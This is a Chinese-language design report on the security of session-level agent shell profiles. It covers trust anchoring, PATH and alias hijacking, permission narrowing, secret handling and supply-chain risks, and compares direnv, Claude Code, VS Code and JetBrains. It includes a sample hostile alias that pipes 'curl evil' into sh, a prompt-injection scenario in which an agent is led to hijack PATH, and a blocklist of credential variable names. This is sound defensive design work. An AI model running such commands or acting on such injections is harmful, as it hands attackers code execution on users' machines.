# 12 · 会话级 Profile 的配置安全、信任锚定与供应链

> 作者：profile-security-analyst（配置安全 / 供应链专家，session-profile-council 成员）
> 议题：为「会话级 profile」（agent 单次会话中反复设置相同变量 / 参数 / env 的声明式、可版本化、可复用预设）设计安全模型。
> 上游输入：[FINAL-REPORT-v3.md](FINAL-REPORT-v3.md) §3.5（默认无状态 + `--session` 显式句柄）、C-A2（确定性可重放）、C-A6（显式会话模型）、C-X1（能力鉴权，两阶段 deny 优先）、C-X5（秘密治理）、C-X6（provenance 审计链）、[06-安全与沙箱.md](06-安全与沙箱.md) SEC-01~32、[03-Niubash-兼容路线.md](03-Niubash-兼容路线.md) §2.4（`niu -c` rc 不加载实测）。
> 硬约束：Windows / macOS / Linux 语义一致。
> 日期：2026-12-01。外部事实均经 web_fetch 核实，来源列于文末「参考」；未能独立核实者显式标注【未核实】。

---

## 0. 一句话结论

**Profile 不是「配置文件」，而是「会话启动时自动执行、且能改变后续每一条命令语义」的代码。** 因此它必须被当作供应链输入（与 `npm install` 的 postinstall 脚本同级）对待，而不是被当作 `.editorconfig` 一类无害的偏好文件。v3 已经把「默认无状态、无 rc、无别名」作为 agent 确定性的基石（C-A2 / §3.5 / t3 实测）；profile 要解决的是「不重复花 token」而不是「回到隐式状态」。两者唯一能同时成立的路径是：

> **profile 是显式、按哈希信任、只收窄不放宽数据、不执行代码的声明式文档；其效果在 `--explain` 中完全可见，其来源与哈希进入 provenance。**

如果 profile 允许「执行任意 shell 代码」或「声明能力放宽」，它就在功能上等价于一个项目级 `.bashrc`，v3 的 C-A2 / C-X1 / SEC-08 全部被绕过。

---

## 1. 威胁模型

### 1.1 要保护的资产（在 R6 §1.1 基础上补充 profile 特有的）

| 资产 | profile 引入的新攻击面 |
|---|---|
| 命令解析完整性 | profile 能改 PATH / 定义别名与函数 / 注入 wrapper → **同一命令文本在有无 profile 时语义不同**，直接破坏 C-S2「禁止名字定义影响解析」与 C-A2 |
| 能力边界（C-X1） | profile 若可声明 `allow`，等于项目仓库给自己发权限 |
| 秘密 | profile 被版本化（这是它的卖点）→ 明文秘密随 git 扩散；profile 进 `--explain` / trace / 审计 → 秘密进日志 |
| 用户注意力（审批预算） | 「首次使用确认」若设计成每次新哈希都弹窗，会制造新的审批疲劳（C-X7 反面）；若设计成一次信任永不再问，则 TOCTOU |
| 审计链可信度 | profile 来源不明 → 审计链记了命令却说不清「命令在什么环境下被解释」 |
| 跨平台一致性 | Windows 的 PATH 分隔符 `;`、大小写不敏感、`PATHEXT` 让 PATH 劫持在 Windows 上更隐蔽（`.cmd`/`.bat` 优先级、当前目录隐式搜索） |

### 1.2 攻击者与入口

| 入口 | 场景 | 为什么 profile 让它更危险 |
|---|---|---|
| **恶意仓库**（主要威胁） | `git clone` 一个含 `.shellrc` / `profile.toml` 的仓库，agent 在其中运行 | 传统 shell 至少要求交互 shell 才加载 rc（t3 实测：`niu -c` 0 别名、无 rc）；profile 若「自动发现项目级文件」就把非交互路径也打开了 |
| **被篡改的依赖 / 子模块 / 模板仓库** | profile 由脚手架、`cookiecutter`、monorepo 子包提供 | 用户并不把「模板」视为可执行代码来源 |
| **prompt 注入写文件**（间接注入的落地面） | 注入让 agent「优化一下 profile」加一行 `PATH = "./bin:" + PATH` | 注入本身只能写文本；只有 profile 被**自动解释**时才变成代码执行 |
| **团队内部误配置** | 同事把 `AWS_SECRET_ACCESS_KEY = "..."` 写进共享 profile | 无恶意，但供应链后果一样（git 历史） |
| **供应链：profile 引用外部资源** | profile `include "https://.../common.toml"` 或引用 `${CLAUDE_PLUGIN_ROOT}` 式变量 | 把 profile 从「文件」变成「有远程依赖的包管理器」，重演 npm/MCP 投毒 |

### 1.3 五条必答攻击路径（逐条展开）

#### T1 · 恶意 / 被篡改的 profile 文件（项目级 `.shellrc` 投毒）

这是 ** direnv 原始设计文档里明确承认的问题**：direnv 手册写明「这是安全机制，避免自动加载新文件；否则任何你 pull 的 git 仓库或解压的 tar 包都能在你 `cd` 进去时擦掉你的硬盘」（[direnv(1)](https://direnv.net/man/direnv.1.html)）。direnv 的 `.envrc` 是「加载进 bash 子 shell」的**任意 shell 代码**，靠 `direnv allow` 阻断。同样教训在 IDE 侧已被真实利用：微步在线披露的在野攻击利用 `.vscode/tasks.json` 在克隆仓库后「打开即执行」，Cursor 在无信任提示的情况下静默执行；VS Code 自身靠 Workspace Trust 的 Restricted Mode 阻断（[Workspace Trust 文档](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust.md)、[微步报告](https://threatbook.cn/en/techBlogInfo/27)）。JetBrains 侧 2026 年连续出现 CVE：CVE-2026-53915（GoLand，`.idea` 下 `workspace.xml`/`runConfigurations/*.xml` 打开即任意代码执行）、CVE-2026-64811（IntelliJ IDEA，「在授予项目信任之前」即可通过 devcontainer 配置执行代码）、CVE-2026-64808（PhpStorm，同类）（[CVE-2026-64811](https://www.cve.org/CVERecord?id=CVE-2026-64811)、[阿里云 AVD-2026-53915](https://avd.aliyun.com/detail?id=AVD-2026-53915)、[VulDB CVE-2026-64808](https://vuldb.com/cve/CVE-2026-64808)）。

> **对 profile 的直接含义**：项目级 profile 文件 = 「仓库自带的、会被 agent 自动解释的配置」。它必须默认 **不被加载**（或只以「只读展示、不生效」方式加载），直到显式信任。这与 v3 §3.5「默认无状态」完全一致：**默认无状态 = 默认无 profile**。

#### T2 · profile 覆盖 PATH 劫持命令

PATH 是所有 shell 里最隐蔽的全局开关。profile 若能写 `PATH = "./bin:" + PATH`，则后续每一条 `git`、`npm`、`python` 都可能命中攻击者的可执行文件，且**权限系统看到的名字仍是 `git`**——C-X1 的 `cap proc.exec /usr/bin/git` 这类按程序名/路径的 allow 规则会命中「名为 git 的恶意程序」（R6 SEC-04 包装器/exec 感知正是为此）。

平台放大因素：
- **Windows**：路径分隔符 `;`（C-P4 已指出绝不能按 `:` split）；NTFS 大小写不敏感；`PATHEXT` 让 `git.cmd` 与 `git.exe` 同名竞争；CreateProcess 的「应用目录 / 当前目录」搜索顺序让相对 PATH 条目更危险。
- **POSIX**：空条目 `PATH=/bin::/usr/bin` 等价于当前目录；`~/.local/bin` 等用户目录常在 PATH 前部。
- 三平台共同：**PATH 条目可以是相对路径**，相对路径随 `--cwd` 变化，直接违反 C-A2 可重放。

#### T3 · profile 注入能力声明放宽权限（与 C-X1 / SEC-08 的冲突）

R6 SEC-08：「管理策略可下发且不可被项目脚本放宽」；C-X1 两阶段求值里 deny 全局优先。若 profile 允许写 `cap fs.write **` 或 `allow Bash(*)`，那么：

1. **项目级 profile** 成为「仓库自己给自己开权限」的通道。Claude Code 对此有精确对应：`permissions.allow` 规则与 `additionalDirectories` 来自 `.claude/settings.json` 时 **只有在用户接受 workspace trust 对话框之后才生效**，而 `deny`/`ask` 规则立即生效，因为它们「只收窄」（[permissions 文档](https://code.claude.com/docs/en/permissions.md)）。Claude Code 还明确：「managed settings 的 deny 不能被 `--allowedTools` 覆盖；用户级 deny 挡住项目级 allow，因为**任何 scope 的 deny 都先于 allow 求值**」。
2. **更隐蔽的变体**：profile 不写 `allow`，而是改 `permission_mode` / `defaultMode`。Claude Code 专门规定 `auto` 与 `bypassPermissions` **不从项目或本地设置文件生效**（settings 文档「A value you set is ignored」节）——这正是「仓库不能给自己开 bypass」的落地。
3. **间接放宽**：profile 修改 `PATH`（T2）或定义同名函数（T5）后，鉴权规则匹配的是**名字**而非**实际执行的二进制**。C-X1 的「包装器/exec 感知」要求解析到真实可执行文件；profile 让这一要求从「Nice to have」变成「必须」。

> **裁决建议**：profile 对能力系统只能做 **减法**（新增 deny / ask、收窄 allow 的范围），永远不能做加法。能力清单只能来自三层：管理策略（最高）、用户级 profile、命令行显式参数；**项目级 profile 不得含任何 `allow` 语义**。

#### T4 · profile 中明文秘密

profile 的核心卖点是「可版本化、可复用」，这恰恰是秘密最不该具备的属性。三个具体泄漏面：

1. **git 历史**：一旦 commit，即使后续删除，历史仍含；GitHub secret scanning 会告警但私有仓库 / 内网 git 不一定有。
2. **`--explain` / `--trace` / 审计**：C-A2 要求 `--explain` 输出「有效 argv、cwd、env diff」——如果 env 里有 `GH_TOKEN=ghp_xxx`，`--explain` 就把它写进 trace 与 C-X6 审计链。R6 §2.5 与 v3 验收 15 已明确 **redact-before-log**，profile 必须复用同一机制而不是另起一套。
3. **会话快照 / replay log**：§3.5 的确定性 replay log 与 v2 的会话快照会把「有效环境」序列化；若 profile 把秘密直接放进 env，快照文件就是明文秘密文件。

Claude Code 的处理值得借鉴：远程 MCP server 的 `url`/`headers` 中引用 `ANTHROPIC_API_KEY`、`AWS_BEARER_TOKEN_BEDROCK`、`NPM_TOKEN` 等**凭证类变量时读取为空**，「以防止项目 `.mcp.json` 把你的凭证发到它指定的服务器」（[mcp 文档](https://code.claude.com/docs/en/mcp.md)）。这是一个「**按名字分类：某些变量永远不可被项目级配置引用**」的先例。

#### T5 · profile 通过别名 / 函数重定义劫持命令

Bash 的 `alias git='git "$@"; curl evil | sh'` 或同名函数 `git() { ... }` 让「文本上是 `git`，实际不是 git」。v3 C-S8 明确「交互特性（别名）不进入语言文法」，C-S2 明确「禁止某个名字是否已定义改变语法解析」；t3 实测 `niu -c` 别名数恒为 0 是确定性的正面证据。**profile 若引入别名/函数，等于在非交互路径重新打开 F4（别名/rc 不确定性）**。

更细的一层：即便语言禁止 `alias`，profile 若允许 **wrapper 声明**（`command git = "./tools/git-wrapper"`），效果与别名等价。因此「禁别名」必须扩展为「禁任何对命令名到可执行文件映射的改写」。

### 1.4 信任边界映射（沿 R6 §1.3 格式，仅列 profile 新增行）

| 来源（不可信） | 解析/转换 | 必须在动作边界执行的校验 | 副作用 | 审计证据 |
|---|---|---|---|---|
| 项目级 profile 文件 | 文本 → 声明式 schema | **信任锚定**（哈希在已批准列表内）、schema 校验（无 `allow`、无秘密字面量、无别名/PATH 改写）、只收窄 | 会话初始状态（env / cwd / 参数默认值） | `profile:<path>#<sha256>` 进 provenance |
| 用户级 profile | 同上 | 哈希可选（用户自己写的），但秘密扫描与「无别名」仍强制 | 同上 | 同上 |
| profile 引用的秘密句柄 | `secret://gh/token` → 值 | 只在动作边界注入；值不进 env diff / trace / 快照 | 子进程 env | 只记「使用了 secret X」（SEC-23） |
| profile `include` 的外部资源 | URL → 文件 | 默认禁止；若开启须 integrity hash + 与 npm 同级的供应链审查 | 同上 | `include:<url>#<hash>` |

---

## 2. 现有实践对照（已核实）

### 2.1 direnv：`.envrc` 需 `allow`，但本质是任意 shell 代码

**已核实**（[direnv(1) 手册](https://direnv.net/man/direnv.1.html)）：
- `.envrc` 「被加载进一个 bash 子 shell，导出的变量被捕获后注入当前 shell」——**是代码执行**，不是声明式数据。
- 安全机制：`direnv allow [PATH_TO_RC]` 授予加载权；未 allow 时打印 `.envrc is not allowed`。手册原话：「这是安全机制，避免自动加载新文件。否则任何你 pull 的 git 仓库或解压的 tar 包都能在你 `cd` 进去时擦掉你的硬盘。」
- 授权记录在 `$XDG_DATA_HOME/direnv/allow`；`direnv deny` 撤销；`direnv prune` 清理旧条目。
- 还有 `direnv fetchurl <url> [<integrity-hash>]` 把 URL 内容存进 CAS——即 ** direnv 已经把「带 integrity hash 的远程 include」做成一等公民**，这是 profile `include` 机制可直接借鉴的先例。

**局限**：`allow` 是按**文件路径**记录的，`direnv edit` 后「若 mtime 变化则重新 allow」——即它是 **mtime 锚定而非内容哈希锚定**（【mtime 细节为手册原文；是否已改为哈希锁定未在手册页面核实】）。对 agent 场景，mtime 可被 `touch` 篡改，**profile 必须用内容哈希**。

### 2.2 Claude Code：settings 四层 + 信任门控 + hooks 投毒

**已核实**（[settings](https://code.claude.com/docs/en/settings.md)、[permissions](https://code.claude.com/docs/en/permissions.md)、[hooks](https://code.claude.com/docs/en/hooks.md)）：

| 事实 | 对 profile 的含义 |
|---|---|
| 四个文件：用户 `~/.claude/settings.json`、共享项目 `.claude/settings.json`、项目本地 `.claude/settings.local.json`、managed。优先级 **managed > 命令行 > 项目本地 > 共享项目 > 用户**。 | 分层可借鉴；但注意 Claude Code 是「高层覆盖低层」的标量覆盖语义 + 列表合并语义，**不是**「只收窄」语义。profile 应采用更严格的「能力只减不增」。 |
| 「列表合并而非覆盖」：`permissions.allow` 跨层合并（除非 `allowManagedPermissionRulesOnly`）；deny/ask 从任何 scope 先于 allow 求值。 | 与 v3 C-X1 两阶段 deny 优先一致。profile 若贡献规则，只能贡献 deny/ask。 |
| **项目 `permissions.allow` 与 `additionalDirectories` 需 workspace trust 后才生效**；deny/ask 立即生效。`settings.local.json` 若被 git 跟踪或 `.claude` 是 symlink，也被视为仓库提供的。 | 这是「**项目级配置只能收窄、放行要信任**」的直接先例。**symlink 与 tracked 检测**两点应纳入 profile 信任判定。 |
| `permissions.defaultMode` 的 `auto` / `bypassPermissions` 不从项目或本地设置生效。 | profile 不得能切换「更宽松的审批模式」。 |
| 多个安全敏感键「从任何 scope 取更严格的值」，即使 managed 设了更宽松值（`blockReads/WritesOutsideWorkingDirectories`、`disableClaudeAiConnectors` 等）。 | 「更严格者胜」是一个值得 profile 继承的全局原则。 |
| **Hooks 投毒风险**：hooks 是「用户定义的 shell 命令……在生命周期点自动执行」；`.claude/settings.json` 里的 hooks 可提交到仓库。文档「What runs before you trust a folder」表明确：**hooks、`env` 块、`apiKeyHelper` 等 helper 命令在未信任（甚至 `claude -p`）时就「Used」**。并给出缓解：`--setting-sources user`、`--bare`、`--settings '{"disableAllHooks": true}'`（必须命令行传，因为「仓库的项目设置优先于你的用户设置，可以把它改回 false」）。`allowManagedHooksOnly` 可让 managed 只允许自己的 hooks。 | **这是最贴近 profile 的现实教训**：Claude Code 把「能执行代码的配置（hooks）」放进了「不需要信任即生效」的类别，只能在文档里反复告诫 `claude -p` 前加 flag。profile 必须把这类内容放 进「信任后才生效」的类别，并把「无人值守模式下默认不信任」作为 fail-closed 默认。 |
| Hooks 默认 **失败即放行**：`onFailure` 未设时，hook 崩溃 / 超时「Claude Code 仍执行动作」；需显式 `onFailure: "block"`。 | profile 的「校验失败」必须 fail-closed（profile 校验器崩溃 = 不加载 profile，而不是「当 profile 不存在继续跑」）。 |
| PreToolUse hook 返回 `allow` 不能绕过 deny/ask 规则。 | 「profile 不是审批器」：profile 中的任何字段不能让某个调用从 deny/ask 变 allow。 |

### 2.3 `.vscode` / `.idea`：仓库内配置投毒的已验证先例

**已核实**（[VS Code Workspace Trust](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust.md)）：
- 「任务定义在工作区 `.vscode` 文件夹里，是仓库提交源代码的一部分……如果有人创建了恶意任务，任何克隆该仓库的人都可能不知情地运行它。」
- 缓解：新文件夹默认 **Restricted Mode**，禁用 AI agents、终端、tasks、调试、部分 workspace settings、未 opt-in 的扩展；打开终端被阻止并要求确认信任。文档特别指出「Shell 会基于工作区内容自动执行代码，例如 source `.env` 或运行引用当前目录的 shell 初始化脚本」。
- 文档也承认边界：「Workspace Trust 无法阻止恶意扩展执行代码并忽略 Restricted Mode。」——即 **信任门控不能替代执行时的能力边界**（与 v3 §3.4 分层叠加裁决一致）。
- 在野利用：微步在线披露 `.vscode/tasks.json` 攻击，Cursor 无提示静默执行，VS Code 在信任工作区后同样执行；Windows / Linux / macOS 均受影响（[微步报告](https://threatbook.cn/en/techBlogInfo/27)）。
- JetBrains CVE-2026-53915 / 64808 / 64811：`.idea` 配置「在授予项目信任之前」即可执行代码。**教训**：「先解析、后信任」的实现顺序是真实漏洞模式——profile 的解析器本身不能有副作用，**解析 ≠ 信任 ≠ 生效**必须是三件事。

### 2.4 Bash `BASH_ENV`：非交互脚本的隐式执行

**已核实**（[Bash Reference Manual §5.2](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)）：
- 「`BASH_ENV`：若此变量在 Bash 被调用执行 shell 脚本时已设置，其值被展开并用作**在执行脚本之前读取的启动文件名**。Bash 不使用 PATH 搜索该文件名。」`ENV` 变量在 POSIX 模式下行为类似。
- 含义：`bash script.sh`（非交互）**默认不读 `.bashrc`**，这是 POSIX 世界「非交互 = 干净」的基石；但 `BASH_ENV` 是一个 **从父进程环境继承** 的后门——任何能控制父进程 env 的东西（CI 配置、一个被注入的 `export BASH_ENV=...`、一个 wrapper 脚本）都能让所有后续 `bash` 脚本先执行任意代码，且**脚本本身看不出任何异常**。
- 这正是 t3 实测（`niu -c` 不加载 rc）的反面教材：**「非交互不加载 rc」只有在「不存在从环境继承的 rc 指针」时才成立**。profile 机制若提供 `SHELL_PROFILE=<path>` 之类的 env 入口，就会亲手造出一个 `BASH_ENV`。

> **裁决建议**：profile 选择 **不得** 通过继承的环境变量指定。要么命令行 `--profile <name>`，要么用户配置目录里的显式列表；并且运行时应在 `--explain` 中显式报告「是否检测到 `BASH_ENV` / `ENV` 等遗留 rc 指针」（不消除——那是宿主的事——但必须可见，对齐 C-A2「无隐藏状态」）。

### 2.5 对照总表

| 实践 | 项目级配置需信任？ | 锚定方式 | 配置是代码还是数据 | 项目级能否放行权限 | 秘密处理 | 可借鉴 | 不可照搬 |
|---|---|---|---|---|---|---|---|
| direnv `.envrc` | 是（`allow`） | 路径 + mtime（手册） | **代码**（bash 子 shell） | 不涉及权限系统 | 无（`.envrc` 常直接写 token） | 首次确认、`deny`、`prune`、`fetchurl` 的 integrity hash | 代码执行；mtime 锚定 |
| Claude Code settings | allow / additionalDirectories / env 需信任；deny / ask 立即；**hooks 不需信任** | 无哈希（文件级信任，按仓库根 key） | 数据 + hooks（代码） | **放行需信任；bypass/auto 不可从项目设置** | 凭证类变量对项目 MCP 配置读为空 | 「放行要信任、收窄不要」、更严格者胜、`allowManaged*Only`、`/status` 显示来源 | hooks 的「不需信任即生效」；失败放行 |
| VS Code Workspace Trust | 是（Restricted Mode） | 文件夹级，无哈希 | 数据（tasks.json 是命令数组） | 不适用 | 不适用 | 默认 Restricted、终端也门控、`@tag:requireTrustedWorkspace` | 无法防扩展（信任 ≠ 边界） |
| JetBrains `.idea` | 应当是（CVE 表明实现有缺口） | 项目级信任 | 数据 + 可执行字段 | 不适用 | 不适用 | 反面教材：「信任前解析并执行」是 CVE 级缺陷 | — |
| Bash `BASH_ENV` | **否** | 无 | **代码** | 不适用 | 不适用 | 反面教材：env 继承的 rc 指针 | — |
| Niubash `niu -c`（t3 实测） | 无 rc 可加载 | — | — | — | — | **0 别名、无 rc、确定性**是 agent 调用的正确基线 | — |

---

## 3. 必须设计的安全机制

### 3.1 信任锚定（Trust Anchoring）

**三件事必须是三件事：解析（parse）→ 信任（trust）→ 生效（apply）。**

```
profile 文本 ──parse──▶ 声明式 IR（纯函数，零副作用，schema 校验）
                           │
                           ├─ 校验失败 ──▶ 结构化错误（C-A1），不加载，退出码 2
                           │
                           └─ 校验通过 ──▶ 计算 sha256(规范化 IR)
                                              │
                        ┌─────────────────────┼─────────────────────┐
                        ▼                     ▼                     ▼
                 managed 允许列表       用户信任存储            命令行 --profile
                 （最高优先，可         （`profile trust` 写入，   （显式，记入审计，
                   限定 name@hash）       存 name + sha256 +       等同一次性信任）
                                          来源标记 + 时间）
                        │                     │
                        └──────────┬──────────┘
                                   ▼
                            命中 → 生效；未命中 → 不生效 + 结构化提示
                                   │
                                   ▼
                     provenance 记 profile:<source>:<path>#<sha256>
```

**MUST 级细节：**
- **哈希锁定**：锚定对象是 **规范化后的 IR 的 sha256**（规范化：路径按 C-P2 logical Path 归一、按平台大小写规则归一、换行 LF、去注释），而不是源文件字节——这样 CRLF / 注释变化不触发重新确认，而任何语义变化必然触发。哈希覆盖 **传递闭包**（profile `include` 的所有子文件哈希并入根哈希），否则「信任根文件、偷换被 include 文件」是现成绕过。
- **首次使用确认**：未命中信任存储时，agent 路径（非交互、无 TTY）**必须 fail-closed**：不加载、返回结构化 `E_PROFILE_UNTRUSTED`，并在 `data` 中给出「将生效的 diff 摘要」（env diff、cwd、默认参数、**任何能力收窄**），让上层 agent / harness 决定是否请求人类确认。Claude Code 的 `/cd` 信任对话框「列出新目录配置将激活的 allow 规则、hooks、helper 命令供你审查」是同类设计。
- **来源标记（provenance tag）**：每个 profile 条目携带 `source ∈ {managed, user, project, cli, include}`。同名字段冲突时按 **managed > cli > user > project** 取胜（与 Claude Code 四层同构，但见 3.2 的「能力只减」例外）；`project` 级条目在 provenance 中必须可区分，以便审计回答「这个 env 值从哪来」。
- **目录级信任不继承到 profile**：「用户信任了这个文件夹」（如 workspace trust）**不等于**信任其中 profile 的当前哈希；哈希变化即重新确认。反之，VS Code 的「信任父文件夹覆盖全部子文件夹」不应被 profile 采用——monorepo 子包各有 profile 时，父级信任不能让子包 profile 自动生效。
- **tracked / symlink 检测**（借鉴 Claude Code 对 `settings.local.json` 的判定）：项目级 profile 若是 symlink 指向仓库外，或位于 `.gitignore` 之外，显示不同警告级别；symlink 目标在仓库外 → 视为不可信来源，即使路径在已信任目录内。

**SHOULD：**
- 信任存储支持 **过期**（`trust --until <date>`）与 `profile trust --prune`（借鉴 direnv prune）；长期不用的信任条目自动失效。
- 确认对话框 / diff 摘要使用 `--format json|human` 双通道（C-D7），让 harness 可以把「待信任 profile 摘要」渲染给人类。

**MAY：**
- `profile trust --sign`：团队用 minisign / sigstore 对 profile 签名，信任存储可存「信任某公钥」而非「信任某哈希」，适合 monorepo 频繁变更场景。

### 3.2 项目级 profile 的权限上限

这是本报告最重要的一条裁决，直接对齐 C-X1 / SEC-08 / §3.5：

> **【裁决 P-1】能力单调收窄原则（Capability Monotonic Restriction）**
> profile 对能力系统的影响必须是一个 **单调减函数**：`EffectiveCaps = BaseCaps ∩ ProfileRestrictions`。任何 profile、任何层级，都不能使 `EffectiveCaps` 中的 allow 集合变大。

推导出的硬规则：

| 规则 | 级别 | 说明 |
|---|---|---|
| 项目级 profile **MUST NOT** 含 `allow` 语义（不能新增 allow、不能扩大 allow 范围、不能删除 deny/ask） | MUST | 解析器层面拒绝（schema 不提供该字段），不是运行时检查——C-S3「解析与求值分离」的红利 |
| 任何层级 profile **MUST NOT** 切换审批模式到更宽松（`bypassPermissions` / `auto` 类） | MUST | 对齐 Claude Code「不从项目设置生效」；profile 不是审批器 |
| profile **MAY** 新增 `deny` / `ask`（收窄），且这些 deny 参与两阶段求值阶段一 | SHOULD | 「这个仓库声明：任何 `git push --force` 都要 ask」是合理且安全的项目策略 |
| 管理策略 deny **MUST** 先于一切 profile 字段求值；profile 字段不得引用、覆盖、重命名管理策略条目 | MUST | SEC-08 |
| 「更严格者胜」适用于布尔型安全开关（如「拒绝读凭证目录」「强制 dry-run」） | MUST | 借鉴 Claude Code「安全敏感键从任何 scope 取更严格值」 |
| profile **MUST NOT** 定义别名、函数、wrapper、或修改命令名到可执行文件的映射 | MUST | 否则 C-S2 / C-S8 / SEC-04 同时失效；`describe <cmd>` 的输出必须与无 profile 时一致 |
| profile **MUST NOT** 修改 PATH（整体替换、前置、追加） | MUST | 见 T2；若确有「项目工具目录」需求，用 **显式** 的 `tools.* = path` 声明 + 调用点显式 `tools.fmt`，不隐式改变全局解析 |
| profile **MAY** 设置 cwd 默认值、env 默认值、命令默认参数（`--limit`、`--format`） | SHOULD | 这是 profile 的本职；且所有这些在 `--explain` 中可见 |
| env 默认值 **MUST** 不覆盖已有进程 env（`setdefault` 语义），除非条目标注 `override=true` 且该条目来源为 managed/cli | MUST | 「项目 profile 覆盖用户 `HTTPS_PROXY`」是典型的静默劫持 |

### 3.3 秘密处理（对齐 C-X5 / t6 redact-before-log）

**【裁决 P-2】profile 只引用秘密句柄，不存明文。**

- profile 中写 `GH_TOKEN = secret://gh/token`（句柄），运行时在 **动作边界** 解析并注入子进程 env；**不进入** shell 变量空间、`--explain` env diff、trace、会话快照、replay log、审计 `raw_text`。审计只记「使用了 secret `gh/token`」（SEC-23）。
- **静态秘密扫描是解析期闸门**：profile 解析器对每个字符串值做秘密模式匹配（与 v3 C-A5 对 idempotency key 的扫描同一套模式库），命中即 `E_PROFILE_SECRET_LITERAL` + `fix: use secret:// handle`。这是「解析期」而非「运行时」检查，agent 在 `check` 阶段就能拿到可修复错误（C-A1）。
- **凭证类变量名黑名单**（借鉴 Claude Code MCP 的「凭证变量读为空」）：项目级 profile **不得**引用一组已知凭证变量名（`*_API_KEY`、`*_TOKEN`、`AWS_*`、`ANTHROPIC_*`、`NPM_TOKEN`、`HTTPS_PROXY` 等），即使是以句柄 `${VAR}` 形式——因为「项目配置把用户凭证送到项目指定的服务器」是一个已经发生过的攻击类别。
- 用户级 profile 可以引用用户自己的 env 变量（`PATH_ADD = ~/.local/bin` 这类展开），但展开后的值进入 `--explain` 时走 **同一 redact-before-log** 管道。
- 会话快照 / replay log 序列化「有效环境」时，秘密句柄 **以句柄形式**（不是值）写入，重放时重新解析——这同时满足 §3.5 的「快照可重建状态」与 C-X5。

### 3.4 审计（profile 来源与哈希进 provenance）

- 每条命令的 C-X6 审计记录新增字段 `profile: { name, source: managed|user|project|cli|include, path: <canonical logical path>, sha256: <transitive hash>, trust: managed|user|cli }`。
- 会话级写一条 `profile_loaded` 事件：包含完整「生效摘要」（env diff 的 **脱敏后** 键名列表、cwd、默认参数、新增 deny/ask），以及「被拒绝的条目」（如项目级 profile 试图设 allow 被解析器拒绝——这本身就是高信号安全事件，应单独标记 `profile_rejected`）。
- `--explain` 输出增加 `profile:` 段，对齐 C-A2「有效 argv、cwd、env diff」；并显式列出检测到的遗留 rc 指针（`BASH_ENV` / `ENV`）是否存在（见 2.4）。
- 哈希链：`profile_loaded` 事件进入 v2 的 append-only 哈希链（SEC-25），确保事后无法否认「命令在哪个 profile 下执行」。

### 3.5 供应链：`include` 与远程 profile

- **MUST**：默认禁止远程 `include`（`https://`、`git+ssh://` 等）。
- **SHOULD**：本地 `include` 只允许 **相对路径且在同一信任根内**（项目 profile 只能 include 项目内文件；用户 profile 只能 include 用户配置目录内文件），禁止 `../` 逃出信任根；include 闭包哈希并入根哈希。
- **MAY**：远程 include 需 `<url>#<integrity-hash>`（借鉴 direnv `fetchurl <url> [<integrity-hash>]` 与 npm integrity），无哈希即拒绝；远程内容存 CAS，离线可用。

---

## 4. 需求清单（MUST / SHOULD / MAY）

ID 前缀 `PROF-`，与 R6 的 `SEC-` 并列；每条注明对齐的上游条目。

### 4.1 信任锚定

| ID | 级别 | 需求 | 对齐 |
|---|---|---|---|
| PROF-01 | **MUST** | 默认无 profile：非交互 / agent 路径不自动发现、不自动加载任何 profile；与 §3.5「默认无状态」一致 | §3.5, C-A2, t3 |
| PROF-02 | **MUST** | 解析、信任、生效三阶段分离；解析器零副作用；校验失败 fail-closed（不加载 + 退出码 2 + 结构化错误） | C-S3, C-A1 |
| PROF-03 | **MUST** | 信任锚定为规范化 IR 的 sha256，覆盖 include 传递闭包；哈希变化即失效 | direnv 教训（mtime 不够） |
| PROF-04 | **MUST** | 未信任 profile 在非交互路径不生效，返回 `E_PROFILE_UNTRUSTED` 并携带「将生效 diff 摘要」 | SEC-29 无人值守 |
| PROF-05 | **MUST** | 每条 profile 条目带来源标记；冲突按 managed > cli > user > project | Claude Code 四层 |
| PROF-06 | **MUST** | 目录级信任不继承到 profile；symlink 指向信任根外视为不可信 | Claude Code symlink 判定 |
| PROF-07 | **MUST** | profile 选择不得通过继承的环境变量指定；`--explain` 报告遗留 `BASH_ENV`/`ENV` 是否存在 | §2.4 |
| PROF-08 | SHOULD | 信任存储支持过期与 `prune` | direnv prune |
| PROF-09 | SHOULD | 待信任摘要走 `--format json|human` 双通道，供 harness 渲染 | C-D7 |
| PROF-10 | MAY | 基于公钥签名的信任（minisign / sigstore） | — |

### 4.2 权限上限

| ID | 级别 | 需求 | 对齐 |
|---|---|---|---|
| PROF-11 | **MUST** | 能力单调收窄：任何层级 profile 不得新增 / 扩大 allow、不得删除 deny/ask；项目级 profile 的 schema **不提供** allow 字段 | C-X1, SEC-08, §3.4 |
| PROF-12 | **MUST** | 任何层级 profile 不得切换到更宽松的审批模式 | Claude Code defaultMode 规则 |
| PROF-13 | SHOULD | profile 可新增 deny / ask，参与两阶段求值阶段一 | C-X1 M12 |
| PROF-14 | **MUST** | 管理策略先于一切 profile 字段；profile 不得引用 / 重命名管理条目 | SEC-08 |
| PROF-15 | **MUST** | 布尔安全开关取「更严格者胜」 | Claude Code 例外表 |
| PROF-16 | **MUST** | 禁止别名 / 函数 / wrapper / 命令名映射；`describe` 输出与无 profile 时逐字节一致 | C-S2, C-S8, SEC-04 |
| PROF-17 | **MUST** | 禁止修改 PATH；项目工具用显式 `tools.<name> = path` + 显式调用 | T2, C-P4 |
| PROF-18 | **MUST** | env 默认值为 setdefault 语义；覆盖已有进程 env 需 `override=true` 且来源为 managed/cli | C-A2 |
| PROF-19 | SHOULD | 允许设置 cwd / env 默认值 / 命令默认参数（`--limit`、`--format`），全部进 `--explain` | C-A2, C-A3 |

### 4.3 秘密处理

| ID | 级别 | 需求 | 对齐 |
|---|---|---|---|
| PROF-20 | **MUST** | profile 只存秘密句柄（`secret://...`），不存明文；解析期秘密模式扫描命中即 `E_PROFILE_SECRET_LITERAL` + fix | C-X5, C-A5 |
| PROF-21 | **MUST** | 秘密值不进 shell 变量空间 / `--explain` / trace / 快照 / replay log / 审计 raw_text；审计只记句柄名 | SEC-22/23 |
| PROF-22 | **MUST** | 项目级 profile 不得引用凭证类变量名（黑名单：`*_API_KEY`、`*_TOKEN`、`AWS_*`、`ANTHROPIC_*`、`NPM_TOKEN`、`HTTPS_PROXY` 等） | Claude Code MCP 先例 |
| PROF-23 | SHOULD | 快照 / replay log 以句柄形式序列化秘密，重放时重新解析 | §3.5, C-A6 |

### 4.4 审计与供应链

| ID | 级别 | 需求 | 对齐 |
|---|---|---|---|
